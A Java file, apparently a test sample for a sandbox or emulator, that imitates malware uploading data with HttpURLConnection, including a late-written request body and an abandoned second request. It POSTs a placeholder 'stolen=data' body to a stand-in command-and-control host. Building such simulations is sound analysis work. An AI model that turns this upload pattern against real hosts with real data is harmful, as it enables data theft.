package dev.javabyte.guest.sim;

import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;

/**
 * Imitates a sample that uploads with {@code HttpURLConnection} in the order many do: it calls
 * {@code connect()} first and writes the request body afterwards. On a real JVM the body is
 * part of the request, which leaves when the response is asked for. A second connection is
 * opened and written to but never asked for its response, so that request never leaves.
 */
public final class LateBody {

    public static void main(String[] args) throws Exception {
        HttpURLConnection upload = (HttpURLConnection) new URL("http://c2.latebody.test/upload").openConnection();
        upload.setRequestMethod("POST");
        upload.setDoOutput(true);
        upload.setRequestProperty("Content-Type", "text/plain");
        upload.connect();
        try {
            upload.setDoOutput(true);
            System.out.println("no error after connect");
        } catch (IllegalStateException alreadyConnected) {
            System.out.println("connected: " + alreadyConnected.getMessage());
        }
        try (OutputStream out = upload.getOutputStream()) {
            out.write("BODY-AFTER-CONNECT stolen=data".getBytes(StandardCharsets.UTF_8));
        }
        System.out.println("upload " + upload.getResponseCode());

        HttpURLConnection abandoned = (HttpURLConnection) new URL("https://c2.latebody.test/never").openConnection();
        abandoned.setDoOutput(true);
        abandoned.connect();
        abandoned.getOutputStream().write("NEVER-SENT".getBytes(StandardCharsets.UTF_8));
        System.out.println("done");
    }
}
